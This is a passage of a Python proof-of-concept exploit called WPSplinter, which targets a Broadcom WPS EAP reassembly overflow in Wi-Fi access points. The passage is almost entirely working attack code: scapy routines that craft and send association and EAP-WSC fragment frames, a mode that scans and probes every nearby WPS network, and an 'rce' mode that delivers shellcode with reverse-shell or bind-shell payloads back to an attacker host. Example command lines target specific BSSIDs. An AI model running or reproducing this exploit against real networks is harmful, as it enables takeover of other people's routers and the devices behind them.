                self.target_bssid, build_eapol_frame(last_frag)),
                iface=self.interface, verbose=0)
            time.sleep(0.5)
            self._sniff_eap(timeout=1)
            self._send_deauth()
            return "VULNERABLE"

        eap_any = self._sniff_eap(timeout=3,
            expect_code=EAP_CODE_REQUEST)
        self._send_deauth()
        if eap_any:
            return "VULNERABLE"
        return "NOT_VULN"

    def run_live(self):
        """
        Execute the exploit live. Proper EAP-WSC state machine:
          Auth → Assoc → wait EAP-Req/Identity → EAP-Resp/Identity
          → wait WSC_Start → send fragments (waiting FRAG_ACK each)
        """
        if not HAS_SCAPY:
            print("[!] scapy required")
            return False

        conf.iface = self.interface
        my_mac = self.src_mac.lower()

        # Resolve target: scan if BSSID unknown or channel missing
        if not self.target_bssid or self.channel is None:
            bssid, ch, essid = self.scan_for_target(ssid=self.target_ssid)
            if not bssid:
                self.log("FAIL: AP not found")
                return False
            if not self.target_bssid:
                self.target_bssid = bssid
            self.set_channel(ch)
            if essid:
                self.essid = essid
        else:
            self.set_channel(self.channel)

        # Check mode: delegate to shared _run_check()
        if self.mode == "check":
            result = self._run_check(quiet=False)
            if result == "VULNERABLE":
                print()
                print("  [+] VULNERABLE")
                print("      FRAG_ACK received for declared_len=0xFFFF")
                print("      Bounds check bypass confirmed (no crash)")
                print()
                return True
            elif result == "WPS_BUSY":
                return "wps_busy"
            else:
                print()
                print(f"  [-] NOT VULNERABLE ({result})")
                print()
                return False

        # --- Step 0: Probe Request with WPS IE ---
        wps_probe_ie = (
            b"\x00\x50\xf2\x04" +
            build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
            build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +  # Config Methods: PBC+Display+Label
            build_wps_tlv(0x103C, b"\x01") +  # Request Type: Enrollee, Open 802.1X
            build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +  # Device Password ID: Default PIN
            build_wps_tlv(0x1047, os.urandom(16)) +  # UUID-E
            build_wps_tlv(0x1049, b"\x00\x06\x00\x37\x2A\x00\x01\x20")  # WFA Ext: Version2=0x20
        )
        probe = RadioTap() / \
            Dot11(type=0, subtype=4, addr1="ff:ff:ff:ff:ff:ff",
                  addr2=self.src_mac, addr3="ff:ff:ff:ff:ff:ff") / \
            Dot11ProbeReq() / \
            Dot11Elt(ID=0, info=b"") / \
            Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_probe_ie)

        def _probe_resp_filter(p):
            if not p.haslayer(Dot11ProbeResp):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1 and d.addr1.lower() == my_mac
                    and d.addr2 and d.addr2.lower() == self.target_bssid.lower())

        sniffer_probe = AsyncSniffer(iface=self.interface, timeout=3,
            lfilter=_probe_resp_filter)
        sniffer_probe.start()
        time.sleep(0.1)
        for _ in range(5):
            sendp(probe, iface=self.interface, verbose=0)
            time.sleep(0.05)
        # Also send directed probe
        probe_dir = RadioTap() / \
            Dot11(type=0, subtype=4, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11ProbeReq() / \
            Dot11Elt(ID=0, info=b"") / \
            Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_probe_ie)
        for _ in range(3):
            sendp(probe_dir, iface=self.interface, verbose=0)
            time.sleep(0.05)
        sniffer_probe.join()
        if sniffer_probe.results:
            for pr in sniffer_probe.results:
                if pr.haslayer(Dot11Elt) and pr[Dot11Elt].ID == 0:
                    self.essid = pr[Dot11Elt].info.decode(errors='ignore')
                    self.log(f"ESSID: {self.essid}")
                    break

        time.sleep(0.2)

        # --- Step 1: 802.11 Authentication ---
        auth = RadioTap() / \
            Dot11(type=0, subtype=11, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11Auth(algo=0, seqnum=1, status=0)

        def _auth_filter(p):
            if not p.haslayer(Dot11Auth):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1 and d.addr1.lower() == my_mac
                    and d.addr2 and d.addr2.lower() == self.target_bssid.lower())
        sniffer = AsyncSniffer(iface=self.interface, timeout=5,
            lfilter=_auth_filter)
        sniffer.start()
        time.sleep(0.1)
        for _ in range(5):
            sendp(auth, iface=self.interface, verbose=0)
            time.sleep(0.05)
        sniffer.join()
        if not sniffer.results:
            self.log("FAIL: No authentication response from AP")
            return False
        self.log("Authentication OK")

        # --- Step 2: Association with WPS IE ---
        wps_assoc_ie = (
            b"\x00\x50\xf2\x04" +
            build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
            build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +  # Config Methods: PBC+Display+Label
            build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +  # Device Password ID: Default PIN
            build_wps_tlv(0x103C, b"\x01") +  # Request Type: Enrollee, Open 802.1X
            build_wps_tlv(0x1049, b"\x00\x06\x00\x37\x2A\x00\x01\x20")  # WFA Ext: Version2=0x20
        )
        assoc = RadioTap() / \
            Dot11(type=0, subtype=0, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11AssoReq(cap=0x0431, listen_interval=3) / \
            Dot11Elt(ID=0, info=self.essid.encode() if hasattr(self, 'essid') else b"vulnerable") / \
            Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_assoc_ie)

        def _assoc_filter(p):
            if not p.haslayer(Dot11AssoResp):
                return False
            d = get_dot11(p)
            return d is not None and d.addr1 and d.addr1.lower() == my_mac
        sniffer2 = AsyncSniffer(iface=self.interface, timeout=5,
            lfilter=_assoc_filter)
        sniffer2.start()
        time.sleep(0.1)
        for _ in range(5):
            sendp(assoc, iface=self.interface, verbose=0)
            time.sleep(0.05)
        sniffer2.join()
        if not sniffer2.results:
            self.log("FAIL: No Association Response")
            return False
        assoc_resp = sniffer2.results[0]
        if assoc_resp.haslayer(Dot11AssoResp):
            status = assoc_resp[Dot11AssoResp].status
            if status != 0:
                self.log(f"FAIL: Association rejected (status={status})")
                return False
        self.log("Association OK")

        time.sleep(0.3)

        # --- Step 2b: Send EAPOL-Start to trigger EAP from AP ---
        eapol_start = RadioTap() / \
            Dot11(type=2, subtype=0, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid,
                  FCfield="to_DS") / \
            LLC(dsap=0xaa, ssap=0xaa, ctrl=3) / \
            SNAP(OUI=0, code=0x888e) / \
            Raw(load=struct.pack(">BBH", 1, 1, 0))  # EAPOL v1 type=Start len=0

        eap_req = None
        for attempt in range(5):
            sendp(eapol_start, iface=self.interface, verbose=0)
            eap_req = self._sniff_eap(timeout=3, expect_code=EAP_CODE_REQUEST)
            if eap_req:
                break
            time.sleep(0.5)

        # --- Step 3: Wait for EAP-Request/Identity from AP ---
        if not eap_req:
            target_lower = self.target_bssid.lower()
            def _any_from_ap(p):
                d = get_dot11(p)
                if d is None:
                    return False
                return ((d.addr1 and d.addr1.lower() == my_mac) or
                        (d.addr2 and d.addr2.lower() == target_lower))
            sendp(eapol_start, iface=self.interface, verbose=0)
            debug_pkts = sniff(iface=self.interface, timeout=5,
                              lfilter=_any_from_ap)
            if debug_pkts:
                for dp in debug_pkts[:10]:
                    eap_check = parse_eap_from_frame(dp)
                    if eap_check and eap_check["code"] == EAP_CODE_REQUEST:
                        eap_req = eap_check
                        break

        if not eap_req:
            self._send_deauth()
            self.log("WPS session not available (slot may be locked)")
            return "wps_busy"
        self.log("EAP Identity exchange started")

        # --- Step 4-5: Identity exchange + WSC_Start ---
        identity_str = b"WFA-SimpleConfig-Enrollee-1-0"

        def _send_identity(eid):
            resp = struct.pack(">BBH", EAP_CODE_RESPONSE, eid,
                               5 + len(identity_str))
            resp += bytes([EAP_TYPE_IDENTITY]) + identity_str
            sendp(build_802_11_data(self.src_mac, self.target_bssid,
                self.target_bssid, build_eapol_frame(resp)),
                iface=self.interface, verbose=0)

        _send_identity(eap_req["id"])
        last_id = eap_req["id"]
        wsc_start = None
        deadline = time.time() + 10
        while time.time() < deadline:
            remaining = max(0.1, deadline - time.time())
            eap = self._sniff_eap(timeout=min(2.0, remaining),
                                  expect_code=EAP_CODE_REQUEST)
            if not eap:
                _send_identity(last_id)
                continue
            if eap.get("wsc_opcode") == WSC_Start:
                wsc_start = eap
                break
            if eap.get("type") == EAP_TYPE_IDENTITY:
                last_id = eap["id"]
                _send_identity(last_id)

        if not wsc_start:
            self._send_deauth()
            self.log("WPS session not available (no WSC_Start)")
            return "wps_busy"
        self.log("WSC session established")

        # --- Step 6: Send fragments ---
        fragments = self.build_overflow_fragments(start_eap_id=wsc_start["id"])
        current_eap_id = wsc_start["id"]

        for i, (eap_data, desc) in enumerate(fragments):
            eap_data = bytearray(eap_data)
            eap_data[1] = current_eap_id
            eap_data = bytes(eap_data)

            eapol = build_eapol_frame(eap_data)
            frame = build_802_11_data(self.src_mac, self.target_bssid,
                                      self.target_bssid, eapol)
            sendp(frame, iface=self.interface, verbose=0)

            is_last = (i == len(fragments) - 1)
            if not is_last:
                frag_ack = self._sniff_eap(timeout=5,
                    expect_code=EAP_CODE_REQUEST, expect_wsc=WSC_FRAG_ACK)
                if frag_ack:
                    current_eap_id = frag_ack["id"]
                else:
                    eap_any = self._sniff_eap(timeout=3,
                        expect_code=EAP_CODE_REQUEST)
                    if eap_any:
                        current_eap_id = eap_any["id"]
                    else:
                        self.log("WARNING: No FRAG_ACK (AP may have crashed)")
                        break

        # --- Step 7: Mode-specific post-fragment action ---
        if self.mode == "rce":
            self.log("Sending overflow + trigger frames ...")
            time.sleep(0.5)

            for attempt in range(5):
                trigger_eap = build_eap_wsc_fragment(
                    identifier=current_eap_id + attempt + 1,
                    opcode=WSC_MSG,
                    flags=0,
                    payload=b"\x00" * 16,
                )
                trigger_frame = build_802_11_data(
                    self.src_mac, self.target_bssid,
                    self.target_bssid,
                    build_eapol_frame(trigger_eap))
                sendp(trigger_frame, iface=self.interface, verbose=0)
                time.sleep(0.1)
            time.sleep(1)

            reauth = RadioTap() / \
                Dot11(type=0, subtype=11, addr1=self.target_bssid,
                      addr2=self.src_mac, addr3=self.target_bssid) / \
                Dot11Auth(algo=0, seqnum=1, status=0)
            def _reauth_filter(p):
                if not p.haslayer(Dot11Auth):
                    return False
                d = get_dot11(p)
                return (d is not None and d.addr1
                        and d.addr1.lower() == my_mac
                        and d.addr2
                        and d.addr2.lower() == self.target_bssid.lower())
            sniffer_ra = AsyncSniffer(iface=self.interface, timeout=3,
                lfilter=_reauth_filter)
            sniffer_ra.start()
            time.sleep(0.05)
            for _ in range(3):
                sendp(reauth, iface=self.interface, verbose=0)
                time.sleep(0.05)
            sniffer_ra.join()
            if sniffer_ra.results:
                reassoc = RadioTap() / \
                    Dot11(type=0, subtype=0, addr1=self.target_bssid,
                          addr2=self.src_mac, addr3=self.target_bssid) / \
                    Dot11AssoReq(cap=0x0431, listen_interval=3) / \
                    Dot11Elt(ID=0, info=self.essid.encode() if hasattr(self, 'essid') else b"vulnerable") / \
                    Dot11Elt(ID=1,
                             info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
                    Dot11Elt(ID=221, info=(
                        b"\x00\x50\xf2\x04" +
                        build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
                        build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +
                        build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +
                        build_wps_tlv(0x103C, b"\x01") +
                        build_wps_tlv(0x1049,
                                      b"\x00\x06\x00\x37\x2A\x00\x01\x20")
                    ))
                def _reassoc_filter(p):
                    if not p.haslayer(Dot11AssoResp):
                        return False
                    d = get_dot11(p)
                    return (d is not None and d.addr1
                            and d.addr1.lower() == my_mac)
                sniffer_as = AsyncSniffer(iface=self.interface, timeout=3,
                    lfilter=_reassoc_filter)
                sniffer_as.start()
                time.sleep(0.05)
                for _ in range(3):
                    sendp(reassoc, iface=self.interface, verbose=0)
                    time.sleep(0.05)
                sniffer_as.join()
                # ignore assoc result - try trigger anyway

            time.sleep(0.3)

            # Phase 3: Send EAP triggers after re-association
            for attempt in range(5):
                trigger_eap = build_eap_wsc_fragment(
                    identifier=current_eap_id + attempt + 10,
                    opcode=WSC_MSG,
                    flags=0,
                    payload=b"\x00" * 16,
                )
                trigger_frame = build_802_11_data(
                    self.src_mac, self.target_bssid,
                    self.target_bssid,
                    build_eapol_frame(trigger_eap))
                sendp(trigger_frame, iface=self.interface, verbose=0)
                time.sleep(0.1)

            # Also try EAP-Response/Identity (different EAP type path)
            for attempt in range(3):
                ident_eap = struct.pack(">BBH",
                    EAP_CODE_RESPONSE,
                    current_eap_id + attempt + 20, 5)
                ident_eap += bytes([EAP_TYPE_IDENTITY])
                ident_frame = build_802_11_data(
                    self.src_mac, self.target_bssid,
                    self.target_bssid,
                    build_eapol_frame(ident_eap))
                sendp(ident_frame, iface=self.interface, verbose=0)
                time.sleep(0.1)

            print()
            print("  [+] PAYLOAD DELIVERED")
            print("      Overflow + trigger frames sent")
            print("      Shellcode should be executing on target")
            print()
            time.sleep(2)
            return True

        return False


    def run_analyze(self, scan_time=2):
        """Scan all nearby networks and check each WPS-enabled AP."""
        if not HAS_SCAPY:
            print("[!] scapy required")
            return

        conf.iface = self.interface
        networks = self.scan_all_networks(scan_time=scan_time)
        if not networks:
            print("[!] No networks found")
            return

        total = len(networks)
        wps_count = sum(1 for n in networks if n["wps"])
        print(f"[*] Found {total} networks ({wps_count} with WPS)\n")

        hdr = (f"  {'#':<7}{'ESSID':<30} {'BSSID':<19} "
               f"{'CH':>2}  {'Crypto':<10} {'WPS':<5} {'WPSplinter'}")
        print(hdr)
        print(f"  {'─' * (len(hdr) - 2)}")

        sorted_nets = sorted(
            networks,
            key=lambda x: (not x["wps"], x["channel"], x["essid"]))

        results = []
        for idx, net in enumerate(sorted_nets, 1):
            num = f"{idx}/{total}"
            essid = net["essid"][:29]
            wps_str = "Yes" if net["wps"] else "No"

            if net["wps"]:
                self.target_bssid = net["bssid"].lower()
                self.channel = net["channel"]
                self.src_mac = self._random_mac()
                self.essid = net["essid"]
                status = self._run_check(quiet=True)
            else:
                status = "--"

            print(f"  {num:<7}{essid:<30} {net['bssid']:<19} "
                  f"{net['channel']:>2}  {net['crypto']:<10} "
                  f"{wps_str:<5} {status}")
            results.append({**net, "status": status})

        print(f"  {'─' * (len(hdr) - 2)}")
        #vuln = sum(1 for r in results if r["status"] == "VULNERABLE")
        #if vuln:
        #    print(f"\n  [!] {vuln} VULNERABLE network(s) found\n")
        #else:
        #    print(f"\n  [*] No vulnerable networks found\n")


# ============================================================
# Main
# ============================================================

def main():
    parser = argparse.ArgumentParser(
        description="WPSplinter PoC - Broadcom WPS EAP Reassembly Overflow",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Modes:
  analyze  Scan all nearby networks and check each WPS-enabled AP
  check    Verify vulnerability without crashing (sends one fragment)
  rce      Remote code execution (default payload: creates /tmp/wpspwn)

RCE payloads (--mode rce):
  (default)                   Create /tmp/wpspwn on target
  --lhost IP --lport PORT     Reverse shell back to attacker
  --bindport PORT             Bind shell on target (you connect to it)

Examples:
  %(prog)s -i wlan0mon --mode analyze
  %(prog)s -i wlan0mon -s vulnerable --mode check
  %(prog)s -i wlan0mon -b CC:ED:DC:90:9F:05 --mode rce --bindport 31337
  %(prog)s -i wlan0mon -b CC:ED:DC:90:9F:05 --mode rce --lhost 10.0.0.1 --lport 4444
        """
    )
    parser.add_argument("--bssid", "-b", default=None,
                        help="Target AP BSSID (or use --ssid to scan)")
    parser.add_argument("--ssid", "-s", default=None,
                        help="Target AP ESSID (scans channels 1-13 to find it)")
    parser.add_argument("--interface", "-i", required=True,
                        help="Monitor-mode interface (e.g. wlan0mon)")
    parser.add_argument("--mode", choices=["analyze", "check", "rce"],
                        default="check")
    parser.add_argument("--lhost", default=None,
                        help="RCE: reverse shell connect-back IP")
    parser.add_argument("--lport", type=int, default=None,
                        help="RCE: reverse shell connect-back port")
    parser.add_argument("--bindport", type=int, default=None,
                        help="RCE: bind shell on target (listen on PORT)")

    args = parser.parse_args()

    if args.mode != "analyze" and not args.bssid and not args.ssid:
        parser.error("--bssid (-b) or --ssid (-s) is required "
                     "(except for --mode analyze)")

    if args.mode == "analyze":
        exploit = WPSplinterExploit(
            interface=args.interface,
            mode="check",
        )
        exploit.run_analyze()
        return

    shellcode = None
    if args.mode == "rce":
        if args.lhost and args.lport:
            shellcode = build_revshell_shellcode(args.lhost, args.lport)
            print(f"[*] Payload:  Reverse shell -> {args.lhost}:{args.lport}")
        elif args.lhost or args.lport:
            print("[!] --lhost and --lport must both be specified")
            sys.exit(1)
        elif args.bindport:
            shellcode = build_bindshell_shellcode(args.bindport)
            print(f"[*] Payload:  Bind shell on port {args.bindport}")
        else:
            shellcode = SHELLCODE_CREATEFILE
            print("[*] Payload:  Create file (/tmp/wpspwn)")

    exploit = WPSplinterExploit(
        interface=args.interface,
        target_bssid=args.bssid,
        target_ssid=args.ssid,
        mode=args.mode,
        shellcode=shellcode,
    )

    WPS_RETRY_WAIT = 45
    WPS_MAX_RETRIES = 3

    result = exploit.run_live()

    if result == "wps_busy":
        for retry in range(1, WPS_MAX_RETRIES + 1):
            print(f"[*] WPS session locked, waiting {WPS_RETRY_WAIT}s "
                  f"before retry ({retry}/{WPS_MAX_RETRIES}) ...")
            time.sleep(WPS_RETRY_WAIT)
            exploit.src_mac = exploit._random_mac()
            result = exploit.run_live()
            if result != "wps_busy":
                break


if __name__ == "__main__":
    main()